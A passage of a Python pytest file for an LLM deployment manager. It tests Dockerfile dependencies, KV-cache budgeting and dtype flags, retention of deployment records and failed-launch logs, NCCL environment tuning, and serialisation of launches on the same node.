    inside the image.source label. `openssh-client` is for the `ib_write_bw`
    and nccl-tests link rungs (`links/runner.py`), `iproute2` for
    `host.local_interface_for`; the launcher itself needs only the docker CLI.
    """
    directives = _uncommented((REPO / "Dockerfile").read_text())
    installed = {line.strip().rstrip("\\").strip() for line in directives.splitlines()}
    for package in ("openssh-client", "iproute2", "curl", "ca-certificates"):
        assert package in installed, package

    # The docker CLI is the one binary the launcher execs, and it is NOT apt's
    # docker.io: that is 128 MB installed and most of it is the daemon and
    # containerd, which this image must never start. One static client binary,
    # from a pinned URL -- unpinned, the image could not be rebuilt.
    assert "download.docker.com" in directives
    assert re.search(r"DOCKER_CLI_VERSION=\d+\.\d+\.\d+", directives)
    assert "docker.io" not in installed
    # Both architectures resolve, or the arm64 half of the manifest is an
    # image that cannot launch anything.
    assert "x86_64" in directives and "aarch64" in directives


def test_the_manager_hands_the_runtime_the_fit_gates_own_number(tmp_path):
    """End to end: what the gate budgeted, plus the launch margin, is what the
    command asks for -- see DeploymentManager.KV_CACHE_LAUNCH_MARGIN_BYTES."""
    fit = fx.fits()
    fit.breakdown.kv_cache = 9 * fx.GIB
    manager = make_manager(tmp_path, probe=FakeProbe())

    dep = manager.launch(fx.QWEN3_30B_A3B, fx.single_node_plan(), fit, "vllm", 8192, 64)
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)

    assert manager.adapter.launches, "no command was rendered"
    expected = 9 * fx.GIB + DeploymentManager.KV_CACHE_LAUNCH_MARGIN_BYTES
    argv = manager.adapter.launches[-1]
    assert argv[argv.index("--kv-cache-memory-bytes") + 1] == str(expected)


def test_a_model_with_no_kv_cache_asks_for_nothing(tmp_path):
    """Zero is not a budget of zero -- it is the absence of one. Sending it
    would tell the runtime to allocate no cache at all."""
    manager = make_manager(tmp_path, probe=FakeProbe())
    fit = fx.fits()
    fit.breakdown.kv_cache = 0
    record = type("R", (), {"deployment": type("D", (), {"fit": fit, "shape": fx.LLAMA_3_3_70B})()})()

    assert manager._launch_kv_cache_bytes(record) is None


def test_qwen4_with_a_draft_reserves_what_the_gate_approved(tmp_path):
    """Qwen4's reservation is the gate's figure exactly -- including the draft
    head's own cache, which a speculative launch adds on top of the physical
    allocation. Recomputing the allocation alone refused every such launch."""
    from dataclasses import replace
    from tests.unit.test_qwen4_cache import qualified_deployment

    dep = qualified_deployment()
    draft_kv = 3 * fx.GIB
    approved = dep.fit.breakdown.kv_cache + draft_kv
    dep = replace(dep, fit=replace(dep.fit, breakdown=replace(dep.fit.breakdown, kv_cache=approved)))
    manager = make_manager(tmp_path, probe=FakeProbe())

    assert manager._launch_kv_cache_bytes(type("R", (), {"deployment": dep})()) == approved


def _terminal_dep(i: int) -> Deployment:
    """A persistable record, built from the contract rather than a dict, so a
    field added to Deployment fails here rather than silently going unwritten."""
    return Deployment(
        deployment_id="d-%03d" % i,
        served_name="model-%d" % i,
        shape=fx.QWEN3_30B_A3B,
        plan=fx.single_node_plan(),
        fit=fx.fits(),
        runtime="vllm",
        state=S.FAILED,
        backend_url=None,
        context_length=8192,
        max_concurrent_seqs=64,
        started_at=None,
        last_error="EngineCore failed to start.",
    )


def test_a_record_written_before_the_graph_capture_fields_existed_still_decodes():
    """store.encode()/decode() are hand-written, not a generic dataclass
    walker (see the codec's own comment), so a new field has to be added to
    both explicitly or it silently vanishes across a coordinator restart."""
    from backend.models.deploy import store as store_module

    dep = _terminal_dep(0)
    raw = store_module.encode(dep)
    assert raw["enforce_eager"] is False
    assert raw["cudagraph_capture_sizes"] is None

    # Simulate a record written before these two keys existed at all.
    del raw["enforce_eager"]
    del raw["cudagraph_capture_sizes"]
    decoded = store_module.decode(raw)
    assert decoded.enforce_eager is False
    assert decoded.cudagraph_capture_sizes is None

    # And the values genuinely round-trip when a record does carry them.
    eager_dep = dataclasses.replace(
        dep, enforce_eager=True, cudagraph_capture_sizes=(1, 2, 4, 8)
    )
    round_tripped = store_module.decode(store_module.encode(eager_dep))
    assert round_tripped.enforce_eager is True
    assert round_tripped.cudagraph_capture_sizes == (1, 2, 4, 8)


def test_the_store_keeps_only_the_newest_terminal_records(tmp_path):
    """The age window cannot help: a retry storm's records are all minutes old.

    One failed launch is retried by the restart coordinator, each retry is a
    new deployment id, and a node whose engines are being killed produces one
    every twenty seconds. A week's retention swept once per restart left 1,628
    records and 13 MB on disk, every byte of it returned by the list route.
    """
    import os

    from backend.models.deploy.store import DeploymentStore

    store = DeploymentStore(tmp_path / "deployments")
    for i in range(20):
        path = store.save(_terminal_dep(i))
        # Explicit mtimes: twenty writes inside one filesystem tick would make
        # "newest" a coin toss, and this test is about which ones survive.
        os.utime(path, (1_000_000 + i, 1_000_000 + i))
    live = dataclasses.replace(_terminal_dep(99), deployment_id="d-live", state=S.READY)
    store.save(live)

    removed = store.purge_surplus(keep=5)

    kept = sorted(p.stem for p in (tmp_path / "deployments").glob("*.json"))
    assert removed == 15, removed
    # The newest five failures, and the live one whatever its age.
    assert kept == ["d-015", "d-016", "d-017", "d-018", "d-019", "d-live"], kept


def test_the_store_does_not_read_a_thing_while_it_is_under_the_cap(tmp_path):
    """Called on every terminal transition, so the common case is a listing."""
    from backend.models.deploy.store import DeploymentStore

    store = DeploymentStore(tmp_path / "deployments")
    for i in range(3):
        store.save(dataclasses.replace(_terminal_dep(i), deployment_id="d-%d" % i))

    assert store.purge_surplus(keep=200) == 0
    assert len(list((tmp_path / "deployments").glob("*.json"))) == 3


def test_a_terminal_transition_sweeps_the_surplus(tmp_path):
    """Not only reconcile(): a restart-time sweep cannot hold against a loop
    that writes a record every twenty seconds."""
    from backend.models.deploy import store as store_module

    probe = FakeProbe()
    manager = make_manager(tmp_path, probe=probe, poll_interval_s=0.01)
    for i in range(12):
        manager.store.save(
            dataclasses.replace(_terminal_dep(i), deployment_id="d-old%02d" % i)
        )
    kept = 4
    original = store_module.TERMINAL_RECORDS_KEPT
    store_module.TERMINAL_RECORDS_KEPT = kept
    try:
        dep = manager.launch(
            fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64
        )
        assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)
        probe.kill(dep.backend_url)
        manager.tick()
        manager.tick()
        assert wait_for(lambda: manager.get(dep.deployment_id).state is S.FAILED)
    finally:
        store_module.TERMINAL_RECORDS_KEPT = original

    on_disk = list((tmp_path / "deployments").glob("*.json"))
    assert len(on_disk) <= kept + 1, sorted(p.stem for p in on_disk)


def test_a_failed_launch_keeps_its_log_where_the_next_attempt_cannot_reach_it(tmp_path):
    """The reason a launch failed used to live exactly as long as this process.

    The lines are in a per-deployment buffer in memory, and a retry is a new
    deployment with its own -- so the retry does not overwrite them, a restart
    does. The runtime's own copy is worse off: the container's log is kept on
    the node and a relaunch under the same name starts a new one, so attempt
    N's traceback is out of reach once attempt N+1 is up.

    Both happened here on the same afternoon. The cause of a real failure --
    `No available memory for the cache blocks` -- was read once out of the
    buffer and was unrecoverable eight minutes later, because the coordinator
    had restarted and the container had been relaunched.
    """
    from backend.models.deploy.manager import FAILED_LOG_DIR

    probe = FakeProbe()
    manager = make_manager(tmp_path, probe=probe, poll_interval_s=0.01)
    dep = manager.launch(
        fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64
    )
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)
    manager.adapter.log_tail = "ValueError: No available memory for the cache blocks."
    probe.kill(dep.backend_url)
    manager.tick()
    manager.tick()
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.FAILED)

    kept = tmp_path / FAILED_LOG_DIR / ("%s.log" % dep.deployment_id)
    assert wait_for(kept.exists), "the failed launch kept no log"
    text = kept.read_text()
    # Self-contained: the reader has a deployment id and a question, not this
    # process's memory.
    assert dep.deployment_id in text
    assert fx.QWEN3_30B_A3B.model_id in text
    # The cause, which is the whole point -- the post-mortem's tail, not just
    # the state machine's one-line reason.
    assert "No available memory for the cache blocks" in text


def test_the_kept_log_is_what_log_tail_answers_once_the_buffer_is_gone(tmp_path):
    """A restarted coordinator has the record and none of the lines."""
    from backend.models.deploy.manager import FAILED_LOG_DIR

    probe = FakeProbe()
    manager = make_manager(tmp_path, probe=probe, poll_interval_s=0.01)
    dep = manager.launch(
        fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64
    )
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)
    manager.adapter.log_tail = "ValueError: No available memory for the cache blocks."
    probe.kill(dep.backend_url)
    manager.tick()
    manager.tick()
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.FAILED)
    assert wait_for((tmp_path / FAILED_LOG_DIR / ("%s.log" % dep.deployment_id)).exists)

    # What a restart leaves behind: the record, and an empty buffer.
    manager._records[dep.deployment_id].log_lines.clear()

    answer = manager.log_tail(dep.deployment_id)
    # Named as itself rather than passed off as the live read it is not.
    assert answer["source"] == "archive", answer
    assert any("No available memory" in line for line in answer["lines"]), answer


# -- NCCL, which nothing configured at all until 2026-09-11


def test_a_measured_record_reaches_the_launch_without_anyone_asking(tmp_path, monkeypatch):
    """The point of calibrating: a pair that has been measured launches tuned,
    with no operator action and no flag."""
    from backend.models.bench import measurements as M

    records = tmp_path / "nccl"
    monkeypatch.setattr(M, "nccl_records_dir", lambda: records)
    nodes = fx.pp2_plan().node_ids
    for env, decode_us, bulk in (({}, 17.7, 7.7), ({"NCCL_MAX_NCHANNELS": "2"}, 17.4, 18.1)):
        for size, us, bw in ((M.DECODE_COLLECTIVE_BYTES, decode_us, 0.3),
                             (M.BULK_COLLECTIVE_BYTES, 1.0, bulk)):
            M.save_nccl(M.NcclRecord(
                src=nodes[0], dst=nodes[1], nccl_version="2.31.2", image="img",
                size_band=M.band(size), microseconds=us, busbw_gbps=bw,
                env=env, measured_at=1.0,
            ))

    manager = make_manager(tmp_path)
    monkeypatch.delenv("DERATE_NCCL_ENV", raising=False)
    manager.launch(fx.QWEN3_30B_A3B, fx.pp2_plan(), fx.fits(), "vllm", 8192, 1)
    assert wait_for(lambda: manager.adapter.starts)
    assert ("NCCL_MAX_NCHANNELS", "2") in manager.adapter.starts[0][0].env


def test_prefill_heavy_traffic_bumps_the_setting_at_the_next_launch(tmp_path, monkeypatch):
    """End to end: a model whose OWN traffic is prompt-dominated relaunches on
    the bulk-tuned setting, with nobody asking for it.

    NCCL reads its environment once at communicator init and vLLM builds that
    communicator once at engine startup, so this cannot happen per request --
    the next launch is the only moment the choice exists. Which is why the
    input has to be what the LAST incarnation actually served.
    """
    from backend.models.bench import measurements as M

    monkeypatch.setattr(M, "nccl_records_dir", lambda: tmp_path / "nccl")
    monkeypatch.setattr(M, "workload_records_dir", lambda: tmp_path / "work")
    monkeypatch.delenv("DERATE_NCCL_ENV", raising=False)
    nodes = fx.pp2_plan().node_ids
    for env, decode_us, bulk in (
        ({}, 17.69, 8.09),
        ({"NCCL_MAX_NCHANNELS": "2"}, 17.45, 17.68),
        ({"NCCL_MAX_NCHANNELS": "4"}, 21.87, 18.55),
    ):
        for size, us, bw in ((M.DECODE_COLLECTIVE_BYTES, decode_us, 0.3),
                             (M.BULK_COLLECTIVE_BYTES, 1.0, bulk)):
            M.save_nccl(M.NcclRecord(
                src=nodes[0], dst=nodes[1], nccl_version="2.31.2", image="img",
                size_band=M.band(size), microseconds=us, busbw_gbps=bw,
                env=env, measured_at=1.0,
            ))

    # A summariser: 8k-token prompts, 50-token answers.
    M.save_workload(M.WorkloadRecord("summary", 0.99, 8000.0, 50.0))
    manager = make_manager(tmp_path)
    manager.launch(fx.QWEN3_30B_A3B, fx.pp2_plan(), fx.fits(), "vllm", 8192, 1,
                   served_name="summary")
    assert wait_for(lambda: manager.adapter.starts)
    assert ("NCCL_MAX_NCHANNELS", "4") in manager.adapter.starts[0][0].env, (
        "prefill-dominated traffic should take the bulk winner"
    )


def test_interactive_traffic_keeps_the_setting_that_regresses_nothing(tmp_path, monkeypatch):
    """The same records, the same pair, different traffic -- and the decode
    guard holds. This is the case the guard exists for: a regression here is
    paid dozens of times per output token."""
    from backend.models.bench import measurements as M

    monkeypatch.setattr(M, "nccl_records_dir", lambda: tmp_path / "nccl")
    monkeypatch.setattr(M, "workload_records_dir", lambda: tmp_path / "work")
    monkeypatch.delenv("DERATE_NCCL_ENV", raising=False)
    nodes = fx.pp2_plan().node_ids
    for env, decode_us, bulk in (
        ({}, 17.69, 8.09),
        ({"NCCL_MAX_NCHANNELS": "2"}, 17.45, 17.68),
        ({"NCCL_MAX_NCHANNELS": "4"}, 21.87, 18.55),
    ):
        for size, us, bw in ((M.DECODE_COLLECTIVE_BYTES, decode_us, 0.3),
                             (M.BULK_COLLECTIVE_BYTES, 1.0, bulk)):
            M.save_nccl(M.NcclRecord(
                src=nodes[0], dst=nodes[1], nccl_version="2.31.2", image="img",
                size_band=M.band(size), microseconds=us, busbw_gbps=bw,
                env=env, measured_at=1.0,
            ))

    M.save_workload(M.WorkloadRecord("chat", 0.06, 50.0, 800.0))
    manager = make_manager(tmp_path)
    manager.launch(fx.QWEN3_30B_A3B, fx.pp2_plan(), fx.fits(), "vllm", 8192, 1,
                   served_name="chat")
    assert wait_for(lambda: manager.adapter.starts)
    assert ("NCCL_MAX_NCHANNELS", "2") in manager.adapter.starts[0][0].env


def test_the_operator_setting_wins_over_the_record(tmp_path, monkeypatch):
    """The escape hatch. A value measured since, or one this box needs for a
    reason no sweep captured, must not be argued with by a stored row."""
    from backend.models.bench import measurements as M

    records = tmp_path / "nccl"
    monkeypatch.setattr(M, "nccl_records_dir", lambda: records)
    nodes = fx.pp2_plan().node_ids
    for env, bulk in (({}, 7.7), ({"NCCL_MAX_NCHANNELS": "2"}, 18.1)):
        for size, bw in ((M.DECODE_COLLECTIVE_BYTES, 0.3), (M.BULK_COLLECTIVE_BYTES, bulk)):
            M.save_nccl(M.NcclRecord(
                src=nodes[0], dst=nodes[1], nccl_version="2.31.2", image="img",
                size_band=M.band(size), microseconds=17.0, busbw_gbps=bw,
                env=env, measured_at=1.0,
            ))

    monkeypatch.setenv("DERATE_NCCL_ENV", "NCCL_MAX_NCHANNELS=8")
    manager = make_manager(tmp_path)
    manager.launch(fx.QWEN3_30B_A3B, fx.pp2_plan(), fx.fits(), "vllm", 8192, 1)
    assert wait_for(lambda: manager.adapter.starts)
    assert ("NCCL_MAX_NCHANNELS", "8") in manager.adapter.starts[0][0].env


def test_an_unmeasured_pair_launches_exactly_as_it_always_did(tmp_path, monkeypatch):
    """`{}` is the ordinary answer and it is not a gap. Every launch before
    calibration existed was untuned, and one that finds no record has to be
    identical to those -- not tuned with somebody else's numbers."""
    from backend.models.bench import measurements as M

    monkeypatch.setattr(M, "nccl_records_dir", lambda: tmp_path / "empty")
    monkeypatch.delenv("DERATE_NCCL_ENV", raising=False)
    manager = make_manager(tmp_path)
    manager.launch(fx.QWEN3_30B_A3B, fx.pp2_plan(), fx.fits(), "vllm", 8192, 1)
    assert wait_for(lambda: manager.adapter.starts)
    assert not any(name.startswith("NCCL_MAX") for name, _ in manager.adapter.starts[0][0].env)


def test_nccl_settings_reach_the_containers_env(tmp_path, monkeypatch):
    """The container's env is derate's ONE channel into the engine's process,
    and it is how VLLM_CACHE_ROOT already gets in. A tensor-parallel decode
    step pays dozens of collectives of a few KB each, so per-collective
    overhead is essentially the whole wire cost, and until 2026-09-11 nothing
    in derate/core/backend/ set a single NCCL variable."""
    monkeypatch.setenv("DERATE_NCCL_ENV", "NCCL_PROTO=LL,NCCL_MIN_NCHANNELS=2")
    manager = make_manager(tmp_path)
    manager.launch(fx.QWEN3_30B_A3B, fx.pp2_plan(), fx.fits(), "vllm", 8192, 1)
    assert wait_for(lambda: manager.adapter.starts)
    env = dict(manager.adapter.starts[0][0].env)
    assert env["NCCL_PROTO"] == "LL"
    assert env["NCCL_MIN_NCHANNELS"] == "2"
    # ...beside the cache root, not instead of it.
    assert "VLLM_CACHE_ROOT" in env


def test_a_single_rank_launch_is_told_no_nccl_settings(tmp_path, monkeypatch):
    """There is no communicator to configure. Setting them anyway would put
    variables in an environment nothing reads, which reads as tuning that
    happened."""
    monkeypatch.setenv("DERATE_NCCL_ENV", "NCCL_PROTO=LL")
    manager = make_manager(tmp_path)
    manager.launch(fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 1)
    assert wait_for(lambda: manager.adapter.starts)
    assert "NCCL_PROTO" not in dict(manager.adapter.starts[0][0].env)


def test_a_variable_this_nccl_does_not_read_refuses_the_launch(tmp_path, monkeypatch):
    """The failure this closes. NCCL reads its environment once at init and
    ignores an unknown name with no warning and no error, so a typo produces a
    launch that reports as tuned and runs the defaults. `NCCL_TUNABLES` is the
    image's own string table -- the LOADED libnccl.so.2, not what
    `torch.cuda.nccl.version()` reports, which is the version torch was
    compiled against and differs -- so the name is checked before anything
    starts."""
    monkeypatch.setenv("DERATE_NCCL_ENV", "NCCL_PROTOO=LL")
    manager = make_manager(tmp_path)
    with pytest.raises(ValueError, match="not read by the NCCL in this image"):
        manager.launch(fx.QWEN3_30B_A3B, fx.pp2_plan(), fx.fits(), "vllm", 8192, 1)
    assert manager.list() == []


def test_the_tunable_table_is_the_images_own(tmp_path):
    """Read off libnccl.so.2's string table, not a changelog -- the same
    evidence rule VLLM_KV_CACHE_DTYPES follows. The small-message knobs are
    the ones derate's regime turns on, so their absence would be the bug."""
    from backend.models.Drate_infrince.flags import NCCL_TUNABLES

    for name in (
        "NCCL_PROTO", "NCCL_ALGO", "NCCL_MIN_NCHANNELS", "NCCL_MAX_NCHANNELS",
        "NCCL_NTHREADS", "NCCL_BUFFSIZE", "NCCL_IB_QPS_PER_CONNECTION",
    ):
        assert name in NCCL_TUNABLES, name
    assert "NCCL_PROTOO" not in NCCL_TUNABLES
    assert len(NCCL_TUNABLES) > 200


def test_no_nccl_default_is_shipped(tmp_path):
    """Deliberate, and the test exists so it stays deliberate. Nothing has
    measured a collective on this fabric; forcing the small-message protocol
    would slow the large-message path prefill uses. A value in here would be a
    guess wearing a measurement's clothes."""
    monkeypatch_free = make_manager(tmp_path)
    import os as _os

    assert "DERATE_NCCL_ENV" not in _os.environ or not _os.environ["DERATE_NCCL_ENV"]
    assert monkeypatch_free._nccl_env_for(fx.pp2_plan()) == {}


# -- the KV cache DTYPE, which the gate priced and the launcher could not ask for


def test_the_width_the_gate_sized_with_reaches_the_engine(tmp_path):
    """End to end, through the manager: the whole point of the field.

    Before this, `--kv-cache-memory-bytes` travelled and the WIDTH did not.
    The gate halves `kv_bytes_per_token` for fp8, approves a context on that,
    and hands over the halved byte budget; the engine filled it with fp16
    entries. The budget was honoured so nothing OOMed, and the operator got
    half the context they were promised with nothing anywhere saying so.
    Both halves now travel or neither does.
    """
    manager = make_manager(tmp_path)
    d = manager.launch(
        fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 40960, 1,
        kv_dtype="fp8",
    )
    assert wait_for(lambda: manager.adapter.launches)
    argv = manager.adapter.launches[0]
    assert argv[argv.index("--kv-cache-dtype") + 1] == "fp8"
    # ...and it is on the record, so a coordinator restart relaunches at the
    # same width rather than at the runtime's default.
    assert d.kv_dtype == "fp8"
    assert manager.get(d.deployment_id).kv_dtype == "fp8"


def test_the_record_survives_a_round_trip_through_the_store(tmp_path):
    """A restart that forgot the width would relaunch at the model's own and
    silently halve the context a second time -- the identical bug, moved."""
    from backend.models.deploy import store

    manager = make_manager(tmp_path)
    d = manager.launch(
        fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 40960, 1,
        kv_dtype="fp8",
    )
    back = store.decode(store.encode(d))
    assert back.kv_dtype == "fp8"
    # And a record written before the field existed decodes as the runtime's
    # own default rather than as a width nobody chose.
    raw = store.encode(d)
    del raw["kv_dtype"]
    assert store.decode(raw).kv_dtype is None


def test_a_width_the_runtime_cannot_be_told_refuses_the_launch(tmp_path):
    """`speculative` and `enforce_eager` both refuse rather than drop. This
    one has to, because the caller has ALREADY been handed a fit verdict
    computed at the width."""
    manager = make_manager(tmp_path)
    with pytest.raises(ValueError, match="half the context"):
        manager.launch(
            fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "sglang", 40960, 1,
            kv_dtype="fp8",
        )
    assert manager.list() == [], "nothing was recorded"
    assert manager.adapter.launches == []


def test_a_width_alongside_a_custom_command_refuses(tmp_path):
    """A custom command replaces every plan-derived flag, so --kv-cache-dtype
    would be the one thing that silently did not survive the replacement --
    while the gate had already sized for it."""
    manager = make_manager(tmp_path)
    with pytest.raises(ValueError, match="mutually exclusive"):
        manager.launch(
            fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 40960, 1,
            kv_dtype="fp8", custom_command=("vllm", "serve", "x"),
        )


def test_the_refusal_names_what_a_runtime_cannot_be_told(tmp_path):
    """Same shape as speculative_refusal and graph_capture_refusal: asked
    before a launch, never discovered by one."""
    from backend.models.Drate_infrince.flags import kv_cache_dtype_refusal

    assert kv_cache_dtype_refusal("vllm", "fp8") is None
    assert kv_cache_dtype_refusal("vllm", "fp16") is None
    assert kv_cache_dtype_refusal("vllm", None) is None
    # A runtime with no flag for it refuses rather than dropping it.
    for runtime in ("sglang", "tts"):
        why = kv_cache_dtype_refusal(runtime, "fp8")
        assert why and "half the context" in why, (runtime, why)
    # And an unserveable width refuses on every runtime.
    assert kv_cache_dtype_refusal("vllm", "int8")


def test_the_accepted_values_come_from_the_image_not_a_changelog():
    """`VLLM_KV_CACHE_DTYPES` was read off the pinned image's own
    CacheConfig. Everything derate can RENDER must be in it, or the launch
    dies at load having cleared every gate."""
    from backend.models.Drate_infrince.flags import (
        VLLM_KV_CACHE_DTYPES, _KV_DTYPE_TO_VLLM, render_kv_cache_dtype,
    )
    for key, rendered in _KV_DTYPE_TO_VLLM.items():
        if rendered is not None:
            assert rendered in VLLM_KV_CACHE_DTYPES, key
        assert render_kv_cache_dtype(key) == rendered


def test_only_the_newest_failed_logs_are_kept(tmp_path):
    """A box that fails a lot is the one you want the last few from."""
    from backend.models.deploy.manager import FAILED_LOG_DIR, FAILED_LOGS_KEPT

    probe = FakeProbe()
    manager = make_manager(tmp_path, probe=probe, poll_interval_s=0.01)
    kept_dir = tmp_path / FAILED_LOG_DIR
    kept_dir.mkdir(parents=True)
    for i in range(FAILED_LOGS_KEPT + 12):
        (kept_dir / ("d-old%03d.log" % i)).write_text("old\n")

    dep = manager.launch(
        fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64
    )
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)
    probe.kill(dep.backend_url)
    manager.tick()
    manager.tick()
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.FAILED)

    assert wait_for(lambda: len(list(kept_dir.glob("*.log"))) == FAILED_LOGS_KEPT)
    # The one just written is not the one pruned.
    assert (kept_dir / ("%s.log" % dep.deployment_id)).exists()


def test_reconcile_does_not_restart_the_retention_clock_on_a_settled_record(tmp_path):
    """`store.purge_expired` keys TERMINAL_RETENTION_S off the file's mtime --
    "a record's file is rewritten on every state change, so its mtime is
    exactly when it settled". Reconcile used to re-save every terminal record
    it loaded, unchanged, which made that false: a coordinator restarted more
    often than the window aged out nothing, and only the count cap did any
    work. Seen live as 201 of 205 records sharing one boot timestamp.
    """
    manager = make_manager(tmp_path)
    dep = manager.launch(
        fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 1
    )
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)
    manager.stop(dep.deployment_id)
    assert wait_for(lambda: manager.get(dep.deployment_id).state in TERMINAL)

    path = next(Path(tmp_path).rglob("%s.json" % dep.deployment_id))
    settled_at = path.stat().st_mtime
    os.utime(path, (settled_at - 7200, settled_at - 7200))
    aged = path.stat().st_mtime

    # A fresh manager over the same directory: the reconcile a restart runs.
    reborn = make_manager(tmp_path)
    reborn.reconcile()

    assert path.stat().st_mtime == pytest.approx(aged, abs=1.0), (
        "an unchanged terminal record must keep the mtime that says when it "
        "settled; rewriting it restarts the retention window"
    )


def test_the_in_memory_records_are_capped_the_same_way_disk_is(tmp_path):
    """Disk and the route were both bounded and `_records` was not, so the
    crash loop that left 200 files held 1,094 entries in the process. The
    route's own limit hid it."""
    from backend.models.deploy.store import TERMINAL_RECORDS_KEPT

    manager = make_manager(tmp_path)
    # Real failures, not forced transitions: the adapter refuses every launch,
    # so each one walks the ordinary LAUNCHING -> FAILED path a crash loop
    # walks. Forcing the state instead races the launch worker.
    manager.adapter.fail_with = LaunchError("the backend died during startup", raw="")

    # One at a time: `_find_conflict` refuses a second copy of a model on a
    # node while the first is still LAUNCHING, which is exactly the serialising
    # a real crash loop also does.
    for i in range(TERMINAL_RECORDS_KEPT + 25):
        dep = manager.launch(
            fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 1,
            served_name="crashloop-%03d" % i,
        )
        did = dep.deployment_id
        assert wait_for(
            lambda: manager.get(did) is None or manager.get(did).state in TERMINAL,
            timeout=10.0,
        ), i

    finished = [d for d in manager.list() if d.state in TERMINAL]
    assert len(finished) <= TERMINAL_RECORDS_KEPT, (
        "%d terminal records held in memory against a cap of %d"
        % (len(finished), TERMINAL_RECORDS_KEPT)
    )


def test_a_state_dir_that_cannot_be_written_does_not_fail_the_launch(tmp_path):
    """Losing the evidence is bad; reporting that as the launch's own failure,
    on a launch that already failed, is worse."""
    probe = FakeProbe()
    manager = make_manager(tmp_path, probe=probe, poll_interval_s=0.01)
    # A file where the directory would go: mkdir fails whoever is running this,
    # root included, which a chmod would not.
    blocker = tmp_path / "not-a-directory"
    blocker.write_text("")
    manager.failed_log_dir = blocker / "failed-launches"

    dep = manager.launch(
        fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64
    )
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)
    probe.kill(dep.backend_url)
    manager.tick()
    manager.tick()

    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.FAILED)
    assert "stopped answering" in manager.get(dep.deployment_id).last_error
    assert manager.log_tail(dep.deployment_id)["source"] in ("buffer", "read", "none")


def _record_launch_window(manager):
    """Wrap the adapter's launch so a test can see when each one was inside it.

    The window that matters is the whole of `adapter.launch` -- container
    start, weights, and the engine's memory profiling inside it -- so entry and
    exit are both recorded and the assertion is about overlap, not order.
    """
    events: list[tuple[str, str]] = []
    inner = manager.adapter.launch
    lock = threading.Lock()

    def launch(plan, *args, **kwargs):
        who = kwargs.get("served_name") or plan.node_ids[0]
        with lock:
            events.append(("enter", who))
        try:
            return inner(plan, *args, **kwargs)
        finally:
            with lock:
                events.append(("exit", who))

    manager.adapter.launch = launch
    return events


def test_two_launches_on_one_node_never_profile_at_the_same_time(tmp_path):
    """The whole point: one engine's startup must not run inside another's.

    vLLM sizes its KV cache as `device total x utilization` minus the DEVICE's
    free-memory drop across its own profiling -- not its own allocation. A
    neighbour allocating in that window is billed to whoever is profiling, and
    the loser dies with `No available memory for the cache blocks` after
    minutes of load and graph capture, then retries into the same race. It
    happened three times in a row on spark-26af with an 8B loading inside a
    0.5B's profile.
    """
    manager = make_manager(tmp_path, probe=FakeProbe())
    manager.adapter.launch_delay = 0.3
    events = _record_launch_window(manager)

    threads = [
        threading.Thread(
            target=manager.launch,
            args=(shape, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 8192, 64),
            kwargs={"served_name": name},
        )
        for shape, name in ((fx.QWEN3_30B_A3B, "first"), (fx.LLAMA_3_3_70B, "second"))
    ]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=20)

    assert wait_for(lambda: len([e for e in events if e[0] == "exit"]) == 2), events
    # enter/exit/enter/exit. Any interleaving is two engines profiling at once.
    assert [e[0] for e in events] == ["enter", "exit", "enter", "exit"], events


def test_a_second_node_is_not_made_to_wait_for_the_first(tmp_path):
    """The gate is per node, not a global queue.

    A cluster whose launches serialise across every machine would be slower
    than the problem being solved: two engines on two devices cannot bill each
    other anything.
    """
    manager = make_manager(tmp_path, probe=FakeProbe())
    manager.adapter.launch_delay = 0.4
    events = _record_launch_window(manager)

    threads = [
        threading.Thread(
            target=manager.launch,
            args=(shape, fx.single_node_plan(node), fx.fits(), "vllm", 8192, 64),
            kwargs={"served_name": name},
        )
        for shape, node, name in (
            (fx.QWEN3_30B_A3B, "spark-01", "first"),
            (fx.LLAMA_3_3_70B, "spark-02", "second"),
        )
    ]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=20)

    assert wait_for(lambda: len([e for e in events if e[0] == "exit"]) == 2), events
    # Both inside the launcher before either left it.
    assert [e[0] for e in events][:2] == ["enter", "enter"], events


def test_waiting_out_a_busy_node_is_refused_by_name(tmp_path):
    """Refusing names the node and says what it protected, per the house rule
    that a refusal has to tell you what to change."""
    manager = make_manager(tmp_path, probe=FakeProbe(), ready_timeout_s=0.3)
    # Somebody else is starting on this node, and has not finished.
    assert manager._hold_starting(("spark-01",), deadline=time.time() + 60)
    try:
        deployment = manager.launch(
            fx.LLAMA_3_3_70B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 8192, 64
        )
        assert wait_for(
            lambda: manager.get(deployment.deployment_id).state is S.FAILED, timeout=10
        )
        error = manager.get(deployment.deployment_id).last_error
        assert "still starting on spark-01" in error, error
        assert "memory profiling" in error, error
    finally:
        manager._release_starting(("spark-01",))


def test_a_failed_launch_hands_the_node_back(tmp_path):
    """Otherwise one bad launch closes the node until the coordinator restarts."""
    manager = make_manager(tmp_path, probe=FakeProbe())
    manager.adapter.fail_with = LaunchError("spark-01: refused rank 0: no", raw="")
    first = manager.launch(
